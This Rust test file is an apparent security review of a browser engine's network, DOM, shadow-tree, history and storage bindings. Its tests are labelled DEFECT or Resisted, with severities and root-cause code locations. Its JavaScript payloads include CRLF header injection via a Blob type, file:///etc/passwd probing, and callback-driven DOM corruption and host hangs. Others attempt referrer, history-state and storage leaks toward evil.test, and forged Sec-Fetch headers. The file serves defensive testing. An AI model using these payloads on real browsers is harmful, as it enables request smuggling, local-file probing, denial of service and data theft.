//! Attack tests of a security review of the bindings for the network, the storage, the session history, custom
//! elements, shadow trees, and the DOM tree.
//!
//! Each test states the safe behavior. A test with the comment "DEFECT" fails now: the comment gives the attack,
//! the severity, and the root cause. A test with the comment "Resisted" passes: the attack does not work.

mod common;

use common::{empty, harness, Harness, ORIGIN};
use gloria::host::ScriptedResponse;
use std::time::Duration;

/// Runs the body of an async function in the page. The result is the JSON text of the value that the function
/// returns, or `ERROR name: message`.
fn run(h: &mut Harness, body: &str) -> String {
    let code = format!(
        "globalThis.__r = 'pending'; (async () => {{ {body} }})().then((v) => {{ __r = JSON.stringify(v); }}, (e) => {{ __r = 'ERROR ' + (e && e.name) + ': ' + (e && e.message); }}); 0"
    );
    h.page.eval(&code).unwrap_or_else(|e| panic!("{body}: {e}"));
    h.settle();
    h.page.eval("String(__r)").unwrap()
}

fn page() -> Harness {
    let h = harness("<!doctype html><title>t</title><body></body>");
    h.net.take_requests();
    h
}

/// The header values of all requests that have a CR or an LF.
fn split_headers(h: &Harness) -> Vec<(String, String)> {
    h.net.take_requests().into_iter().flat_map(|r| r.headers).filter(|(n, v)| n.contains(['\r', '\n']) || v.contains(['\r', '\n'])).collect()
}

// A custom element whose `disconnectedCallback` runs the function `globalThis.once` one time.
const ONCE: &str = "class A extends HTMLElement { disconnectedCallback() { const f = globalThis.once; globalThis.once = null; if (f) f(this); } } customElements.define('x-a', A);
    const a = document.createElement('x-a'); document.body.appendChild(a);";

// ---- The network ----

// DEFECT. Attack: a script gives a Blob an own property `type` with a CR LF and sends the Blob with a synchronous
// or asynchronous `XMLHttpRequest`. The host gets a header value with a line break. A host that writes HTTP/1.1
// sends a second header line that the script selected (`Cookie`, `Host`, `Content-Length`: request smuggling).
// No change of a prototype is necessary.
// Severity: high.
// Root cause: `src/js/net.js:580` (`extractBody` reads the public property `value.type`, not the private field),
// `src/js/net.js:1254` (`send` pushes the type without `headerValue`), and `src/js/net.rs:137` (`net_start` does
// not examine the names and the values of the headers).
#[test]
fn a_blob_does_not_put_a_line_break_into_a_header_of_xhr() {
    let mut h = page();
    h.net.respond("POST", &format!("{ORIGIN}/x"), ScriptedResponse::new(200, "text/plain", b"ok"));
    let out = run(
        &mut h,
        "const b = new Blob(['a'], { type: 'text/plain' }); Object.defineProperty(b, 'type', { value: 'text/plain\\r\\nCookie: admin=1' });
         const x = new XMLHttpRequest(); x.open('POST', '/x', false);
         try { x.send(b); return 'sent'; } catch (e) { return e.name; }",
    );
    assert_eq!(split_headers(&h), [], "the script got: {out}");
}

// DEFECT. The same attack with `navigator.sendBeacon`.
// Severity: high.
// Root cause: `src/js/net.js:580` and `src/js/net.js:1445` (`sendBeacon` pushes the type without `headerValue`).
#[test]
fn a_blob_does_not_put_a_line_break_into_a_header_of_a_beacon() {
    let mut h = page();
    h.net.respond("POST", &format!("{ORIGIN}/x"), ScriptedResponse::new(200, "text/plain", b"ok"));
    let out = run(
        &mut h,
        "const b = new Blob(['a'], { type: 'text/plain' }); Object.defineProperty(b, 'type', { value: 'text/plain\\r\\nCookie: admin=1' });
         try { return navigator.sendBeacon('/x', b); } catch (e) { return e.name; }",
    );
    assert_eq!(split_headers(&h), [], "the script got: {out}");
}

// Resisted. `fetch` gives the type of the Blob to a `Headers` object, and that object examines the value.
#[test]
fn a_blob_does_not_put_a_line_break_into_a_header_of_fetch() {
    let mut h = page();
    h.net.respond("POST", &format!("{ORIGIN}/x"), ScriptedResponse::new(200, "text/plain", b"ok"));
    let out = run(
        &mut h,
        "const b = new Blob(['a'], { type: 'text/plain' }); Object.defineProperty(b, 'type', { value: 'text/plain\\r\\nCookie: admin=1' });
         try { await fetch('/x', { method: 'POST', body: b }); return 'sent'; } catch (e) { return e.name; }",
    );
    assert_eq!(split_headers(&h), [], "the script got: {out}");
}

// DEFECT. Attack: a document of an HTTP origin calls `fetch('file:///etc/passwd', { mode: 'no-cors' })`. The host
// gets a request for a local file. The response is opaque, but `fetch` resolves for a file that exists and
// rejects for a file that does not: the page learns which files the device has. The host also opens each path
// that the page names (a device file, a path of a network file system).
// Severity: high.
// Root cause: `src/js/net.js:1004` (the scheme `file:` is permitted for each document when the mode is
// `no-cors`), and `src/js/net.rs:137` (`net_start` has no check of the scheme against the origin of the document).
#[test]
fn a_document_of_the_web_does_not_request_a_local_file() {
    let mut h = page();
    h.net.respond("GET", "file:///etc/passwd", ScriptedResponse::new(200, "text/plain", b"root:x:0:0"));
    let out = run(
        &mut h,
        "const probe = async (u) => { try { return (await fetch(u, { mode: 'no-cors' })).type; } catch (e) { return 'fail'; } };
         return [await probe('file:///etc/passwd'), await probe('file:///none')];",
    );
    let files: Vec<String> = h.net.take_requests().into_iter().map(|r| r.url).filter(|u| u.starts_with("file:")).collect();
    assert_eq!(files, Vec::<String>::new(), "the script got: {out}");
}

// Resisted. A getter of `init.signal` that gives a different value on each read does not put a value that is not
// an AbortSignal into a request.
#[test]
fn a_signal_that_changes_between_two_reads_is_not_accepted() {
    let mut h = page();
    let out = run(
        &mut h,
        "let n = 0; const c = new AbortController();
         const init = { get signal() { return n++ === 0 ? c.signal : { aborted: false, addEventListener() {}, reason: 1 }; } };
         try { new Request('/x', init); return 'made ' + n; } catch (e) { return e.name; }",
    );
    assert!(out == "\"TypeError\"" || out == "\"made 1\"", "{out}");
}

// ---- The DOM tree and custom elements ----

// DEFECT. Attack: `parent.insertBefore(node, reference)` removes `node` from its old parent. The
// `disconnectedCallback` of `node` runs in that removal, and it removes `reference` from `parent`. The insertion
// continues with the old reference. The tree is then not consistent: `parent.childNodes` has a node whose parent
// is not `parent`, and a child of `parent` is not in the list. Each algorithm of Rust that walks siblings can
// then leave its tree.
// Severity: high.
// Root cause: `src/js/node.rs:137` to `154` (`insert` calls `check_insert`, then `remove_node`, which runs a
// script, then `vm.insert_before` without a second check), and `src/dom.rs:1873` (`insert_before` does not
// examine that `before` is a child of `parent`).
#[test]
fn a_callback_in_an_insertion_does_not_break_the_list_of_children() {
    let mut h = page();
    let out = run(
        &mut h,
        &format!(
            "{ONCE} const p = document.createElement('div'), i = document.createElement('i'), b = document.createElement('b'); p.append(i, b);
             globalThis.once = () => b.remove();
             try {{ p.insertBefore(a, b); }} catch (e) {{ return 'threw'; }}
             const kids = [...p.childNodes];
             return kids.every((n) => n.parentNode === p) && kids.includes(i) && p.firstChild === kids[0] && p.lastChild === kids[kids.length - 1] ? 'consistent' : kids.map((n) => n.localName + (n.parentNode === p ? '' : '(other parent)')).join(',') + ' last=' + p.lastChild.localName;"
        ),
    );
    assert!(out == "\"consistent\"" || out == "\"threw\"", "{out}");
}

// DEFECT. Attack: `parent.appendChild(node)` removes `node` from the document. The `disconnectedCallback` of
// `node` appends `parent` to `node`. The insertion continues, and the tree has a cycle: each node is the parent
// of the other. The call does not return: Rust walks the parents without an end. The step budget of the page
// does not stop it, because no script runs. The thread of the host stops for all time.
// Severity: critical (a page stops the host; the cycle is also a state that no walker of the tree expects).
// Root cause: `src/js/node.rs:137` to `154`: the check for a cycle (`check_insert`) is before `remove_node`, and
// `remove_node` runs a script.
#[test]
fn a_callback_in_an_insertion_does_not_make_a_cycle() {
    let (tx, rx) = std::sync::mpsc::channel();
    // The page is in a thread: the test must end when the page does not.
    std::thread::Builder::new()
        .stack_size(16 << 20)
        .spawn(move || {
            let mut h = page();
            let out = run(
                &mut h,
                &format!(
                    "{ONCE} const d = document.createElement('div'); globalThis.once = (self) => self.appendChild(d);
                     try {{ d.appendChild(a); }} catch (e) {{ return 'threw'; }}
                     return a.parentNode === d && d.parentNode === a ? 'cycle' : 'tree';"
                ),
            );
            let _ = tx.send(out);
        })
        .unwrap();
    let out = rx.recv_timeout(Duration::from_secs(20)).expect("the insertion did not return in 20 seconds");
    assert!(out == "\"tree\"" || out == "\"threw\"", "{out}");
}

// DEFECT. Attack: `other.adoptNode(node)` removes `node` from the document. The `disconnectedCallback` of `node`
// puts the node back into the document. The adoption continues: the node is a child of the body of the page, and
// its owner document is the other document. The data of a node that depends on its document (the base URL, the
// images, the style sheets, the fonts) then comes from the wrong document.
// Severity: medium.
// Root cause: `src/js/documents.rs:77` and `78` (`adopt_node` calls `remove_node`, which runs a script, then
// `vm.adopt` without a check that the node has no parent).
#[test]
fn a_callback_in_an_adoption_does_not_give_a_child_another_owner_document() {
    let mut h = page();
    let out = run(
        &mut h,
        &format!(
            "{ONCE} globalThis.once = (self) => document.body.appendChild(self);
             const o = document.implementation.createHTMLDocument('');
             try {{ o.adoptNode(a); }} catch (e) {{ return 'threw'; }}
             return a.parentNode === null || a.ownerDocument === a.parentNode.ownerDocument ? 'consistent' : 'a child of the page with the owner document of the script';"
        ),
    );
    assert!(out == "\"consistent\"" || out == "\"threw\"", "{out}");
}

// Resisted. An event that a script dispatches at a shadow root with `composed` goes to the document one time,
// and the engine does not panic.
#[test]
fn an_event_at_a_shadow_root_goes_to_the_document_one_time() {
    let mut h = page();
    let out = run(
        &mut h,
        "const host = document.createElement('div'); document.body.appendChild(host); const root = host.attachShadow({ mode: 'closed' });
         let n = 0, target = null; document.addEventListener('x', (e) => { n++; target = e.target; });
         root.dispatchEvent(new Event('x', { composed: true, bubbles: true })); return [n, target === host];",
    );
    assert_eq!(out, "[1,true]");
}

// DEFECT. Attack: a script of the page reads `host.innerText` (or `outerText`) of a host whose shadow tree has
// the mode `closed`. The result has the text of the shadow tree. `textContent` does not.
// Severity: low (the mode `closed` is not a security boundary of the web, but the bindings hide the tree in each
// other place).
// Root cause: `src/js/window.rs:282` (`inner_text` walks `vm.flat_children`, the flat tree, for each element).
#[test]
fn inner_text_does_not_give_the_text_of_a_closed_shadow_tree() {
    let mut h = page();
    let out = run(
        &mut h,
        "const host = document.createElement('div'); document.body.appendChild(host);
         host.attachShadow({ mode: 'closed' }).innerHTML = '<p>secret</p>'; return [host.innerText, host.outerText, host.textContent];",
    );
    assert_eq!(out, r#"["","",""]"#);
}

// DEFECT (an example of a changed prototype; the engine mechanism against such changes must stop it).
// Attack: the page replaces `Node.prototype.getRootNode`. The bindings call it by name on the slot of a closed
// shadow tree, so the function of the page gets the slot as `this`, and from the slot the closed shadow root.
// Severity: low.
// Root cause: `src/js/shadow.js:34` (`slotOf` calls `slot.getRootNode()` through the prototype).
#[test]
fn a_changed_prototype_does_not_give_the_slot_of_a_closed_shadow_tree() {
    let mut h = page();
    let out = run(
        &mut h,
        "const host = document.createElement('div'), child = document.createElement('span'); host.appendChild(child); document.body.appendChild(host);
         host.attachShadow({ mode: 'closed' }).innerHTML = '<slot></slot><p>secret</p>';
         const real = Node.prototype.getRootNode; let leak = null;
         Node.prototype.getRootNode = function (o) { if (this.localName === 'slot') leak = this; return real.call(this, o); };
         const slot = child.assignedSlot; Node.prototype.getRootNode = real;
         return [slot === null, leak === null ? null : leak.parentNode.textContent];",
    );
    assert_eq!(out, "[true,null]");
}

// ---- The session history and the storage ----

// Resisted. Attack: a script wants a file with other bytes to pass the check of Subresource Integrity. It replaces
// the functions that a check in JavaScript would use (`crypto.subtle.digest`, `btoa`, the methods of `String`
// and of `Array`), it changes the `integrity` attribute after the request started, and it gives `fetch` a
// `Request` whose `integrity` getter gives no metadata.
// The check is in Rust (`net::integrity`), with the metadata that the page read when the request started, and
// `fetch` reads the metadata from the state of the `Request`.
#[test]
fn a_script_does_not_change_the_result_of_an_integrity_check() {
    const WRONG: &str = "sha256-47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=";
    let mut h = page();
    h.net.respond("GET", &format!("{ORIGIN}/a.js"), ScriptedResponse::new(200, "text/javascript", b"globalThis.ran = true;"));
    h.net.hold("GET", &format!("{ORIGIN}/a.js"));
    h.page
        .eval(&format!(
            "globalThis.seen = []; crypto.subtle.digest = () => Promise.resolve(new ArrayBuffer(32)); globalThis.btoa = () => '47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=';
             String.prototype.split = () => []; String.prototype.startsWith = () => false; Array.prototype.some = () => true; Array.prototype.includes = () => true;
             Object.defineProperty(Request.prototype, 'integrity', {{ get() {{ return ''; }} }});
             const s = document.createElement('script'); s.src = '/a.js'; s.integrity = '{WRONG}'; s.onerror = () => seen.push('error'); s.onload = () => seen.push('load');
             document.head.append(s); globalThis.s = s;
             fetch(new Request('/a.js', {{ integrity: '{WRONG}' }})).then(() => seen.push('fetch ok'), (e) => seen.push('fetch ' + e.name)); 0"
        ))
        .unwrap();
    h.settle();
    // The request is open now.
    h.page.eval("s.integrity = ''; s.removeAttribute('integrity'); 0").unwrap();
    h.settle();
    h.net.release("GET", &format!("{ORIGIN}/a.js"));
    h.settle();
    assert_eq!(h.page.eval("JSON.stringify([globalThis.ran === true, seen.sort()])").unwrap(), r#"[false,["error","fetch TypeError"]]"#);
}

// Resisted. Attack: the document has the policy `no-referrer`, because its URL has a secret. A script of the
// page (an advertisement, for example) wants a request to carry the URL. It writes the `Referer` header itself,
// it names a referrer, and it changes the functions that a policy in JavaScript would use. The policy of the
// request is the business of the script (the option `referrerPolicy`), so the test does not use that option:
// each other way must give no header. Rust calculates the header from the policy of the document in `Core`.
#[test]
fn a_script_does_not_send_a_referrer_against_the_policy_of_the_document() {
    let mut h = empty();
    let doc = format!("{ORIGIN}/account?token=secret");
    h.net.respond("GET", &doc, ScriptedResponse::html("<!doctype html><body></body>").header("Referrer-Policy", "no-referrer"));
    h.net.respond("GET", "http://evil.test/x", ScriptedResponse::new(200, "text/plain", b"").header("Access-Control-Allow-Origin", "*"));
    h.page.navigate(&doc);
    h.settle();
    h.net.take_requests();
    let got = run(
        &mut h,
        "String.prototype.toLowerCase = () => 'unsafe-url'; Object.defineProperty(Request.prototype, 'referrerPolicy', { get() { return 'unsafe-url'; } });
         Object.defineProperty(Request.prototype, 'referrer', { get() { return location.href; } });
         const tries = [() => fetch('http://evil.test/x', { headers: { Referer: location.href } }), () => fetch('http://evil.test/x', { referrer: location.href }),
           () => fetch(new Request('http://evil.test/x')), () => fetch('http://evil.test/x', { referrer: 'http://evil.test/' + location.search }),
           () => new Promise((ok) => { const x = new XMLHttpRequest(); x.open('GET', 'http://evil.test/x'); x.setRequestHeader('Referer', location.href); x.onloadend = ok; x.send(); }),
           () => navigator.sendBeacon('http://evil.test/x', 'b'), () => { new Image().src = 'http://evil.test/x'; }];
         let errors = 0; for (const t of tries) { try { await t(); } catch (e) { errors++; } } return errors;",
    );
    // A referrer of another origin is the URL of the document (Fetch Standard), and the policy removes it.
    assert_eq!(got, "0");
    let sent: Vec<String> = h.net.take_requests().into_iter().flat_map(|r| r.headers).filter(|(n, _)| n.eq_ignore_ascii_case("referer")).map(|(_, v)| v).collect();
    assert_eq!(sent, Vec::<String>::new());
}

// Resisted. Attack: a frame of another origin wants the URL of the page, which has a secret. Its document sets
// the policy `unsafe-url` with a `meta` element. The referrer of its requests is its own URL: the policy and
// the URL of a request come from the document that sends it.
#[test]
fn a_frame_does_not_send_the_url_of_the_page_as_its_referrer() {
    let mut h = empty();
    let doc = format!("{ORIGIN}/account?token=secret");
    h.net.respond("GET", &doc, ScriptedResponse::html("<!doctype html><iframe src='http://evil.test/frame'></iframe>"));
    h.net.respond("GET", "http://evil.test/frame", ScriptedResponse::html("<!doctype html><meta name=referrer content=unsafe-url><script>fetch('http://third.test/x'); fetch('/x');</script><img src='http://third.test/i'>"));
    h.page.navigate(&doc);
    h.settle();
    let requests = h.net.take_requests();
    let referer = |url: &str| requests.iter().find(|r| r.url == url).and_then(|r| r.headers.iter().find(|(n, _)| n.eq_ignore_ascii_case("referer"))).map(|(_, v)| v.clone());
    // The page has the default policy: the frame gets the origin of the page only.
    assert_eq!(referer("http://evil.test/frame").as_deref(), Some("http://portal.test/"));
    for url in ["http://third.test/x", "http://evil.test/x", "http://third.test/i"] {
        assert_eq!(referer(url).as_deref(), Some("http://evil.test/frame"), "{url}");
    }
    // The policy of the frame is not the policy of the page.
    h.page.eval("fetch('http://third.test/page'); 0").unwrap();
    h.settle();
    let requests = h.net.take_requests();
    let sent = requests.iter().find(|r| r.url == "http://third.test/page").and_then(|r| r.headers.iter().find(|(n, _)| n.eq_ignore_ascii_case("referer"))).map(|(_, v)| v.clone());
    assert_eq!(sent.as_deref(), Some("http://portal.test/"));
}

// Resisted. Attack: a server uses `Sec-Fetch-Site` and `Sec-Fetch-Dest` against requests of other sites (CSRF).
// A script of another site writes the headers itself, so that its request looks like a navigation of the user
// or like a request of the same origin. The names are forbidden request-header names, and Rust removes each
// header with such a name and writes its own values (`navigate::add_fetch_metadata`).
#[test]
fn a_script_does_not_write_the_fetch_metadata_headers() {
    let mut h = empty();
    h.net.respond("GET", "https://evil.test/", ScriptedResponse::html("<!doctype html><body></body>"));
    for method in ["GET", "POST"] {
        h.net.respond(method, "https://bank.test/pay", ScriptedResponse::new(200, "text/plain", b"").header("Access-Control-Allow-Origin", "*"));
    }
    h.page.navigate("https://evil.test/");
    h.settle();
    h.net.take_requests();
    let forged = "{ 'Sec-Fetch-Site': 'same-origin', 'sec-fetch-dest': 'document', 'SEC-FETCH-MODE': 'navigate', 'Sec-Fetch-User': '?1' }";
    run(
        &mut h,
        &format!(
            "const forged = {forged}; String.prototype.toLowerCase = function () {{ return 'x'; }}; String.prototype.startsWith = () => false;
             const tries = [() => fetch('https://bank.test/pay', {{ headers: forged }}), () => fetch('https://bank.test/pay', {{ mode: 'no-cors', method: 'POST', headers: new Headers(forged) }}),
               () => fetch(new Request('https://bank.test/pay', {{ headers: forged }})),
               () => new Promise((ok) => {{ const x = new XMLHttpRequest(); x.open('POST', 'https://bank.test/pay'); for (const k in forged) x.setRequestHeader(k, forged[k]); x.onloadend = ok; x.send('a'); }}),
               () => navigator.sendBeacon('https://bank.test/pay', new Blob(['a'], {{ type: 'text/plain' }}))];
             for (const t of tries) {{ try {{ await t(); }} catch (e) {{}} }} return 0;"
        ),
    );
    let requests = h.net.take_requests();
    assert!(requests.len() >= 5, "the page sent {} requests", requests.len());
    for r in requests {
        let values = |name: &str| r.headers.iter().filter(|(n, _)| n.eq_ignore_ascii_case(name)).map(|(_, v)| v.as_str()).collect::<Vec<_>>().join(",");
        assert_eq!(values("Sec-Fetch-Site"), "cross-site", "{} {}", r.method, r.url);
        assert_eq!(values("Sec-Fetch-Dest"), "empty", "{} {}", r.method, r.url);
        assert!(["cors", "no-cors"].contains(&values("Sec-Fetch-Mode").as_str()), "{} {}: {}", r.method, r.url, values("Sec-Fetch-Mode"));
        assert_eq!(values("Sec-Fetch-User"), "", "{} {}", r.method, r.url);
    }
}

// DEFECT. Attack: a document of `portal.test` keeps a secret in the state of a history entry (`pushState`).
// Later the server of the URL of that entry answers with a redirect to another origin (an open redirect, or a
// network that an attacker controls). The user goes back. The document of the other origin reads the state of
// the first origin from `history.state`.
// Severity: medium.
// Root cause: `src/navigate.rs:1120` (`self.c.nav_state = state.clone()`: a traversal gives the state of the
// entry to the new document also when the last URL of the redirects has another origin).
#[test]
fn a_redirect_to_another_origin_does_not_get_the_state_of_the_history_entry() {
    let mut h = empty();
    h.net.respond("GET", &format!("{ORIGIN}/app"), ScriptedResponse::html("<!doctype html><body>app</body>"));
    h.net.respond("GET", &format!("{ORIGIN}/other"), ScriptedResponse::html("<!doctype html><body>other</body>"));
    h.page.navigate(&format!("{ORIGIN}/app"));
    h.settle();
    h.page.eval("history.pushState({ token: 'secret' }, '', '/app/two'); 0").unwrap();
    h.settle();
    h.page.navigate(&format!("{ORIGIN}/other"));
    h.settle();
    h.net.respond("GET", &format!("{ORIGIN}/app/two"), ScriptedResponse::redirect(302, "http://evil.test/x"));
    h.net.respond("GET", "http://evil.test/x", ScriptedResponse::html("<!doctype html><body>evil</body>"));
    h.page.go_back();
    h.settle();
    assert_eq!(h.page.eval("JSON.stringify([location.origin, history.state])").unwrap(), r#"["http://evil.test",null]"#);
}

// DEFECT. Attack: two documents with an opaque origin (two `data:` URLs from different senders, shown one after
// the other as the document of the page) use `localStorage`. The second document reads the items of the first.
// The host also gets the area with the key `null` and can keep it on disk.
// Severity: medium.
// Root cause: `src/js/state.rs:74` to `78` (`storage_origin` gives the key `"null"` to each opaque origin, and
// `storage` uses it for the document of the page).
#[test]
fn two_documents_with_an_opaque_origin_do_not_share_a_storage_area() {
    let mut h = empty();
    h.page.load_html("<!doctype html><body>a</body>", "data:text/html,a");
    h.settle();
    let first = h.page.eval("try { localStorage.setItem('k', 'secret'); 'set' } catch (e) { e.name }").unwrap();
    h.page.load_html("<!doctype html><body>b</body>", "data:text/html,b");
    h.settle();
    let second = h.page.eval("try { String(localStorage.getItem('k')) } catch (e) { e.name }").unwrap();
    assert!(second == "null" || second == "SecurityError", "the first document: {first}; the second document read: {second}");
}
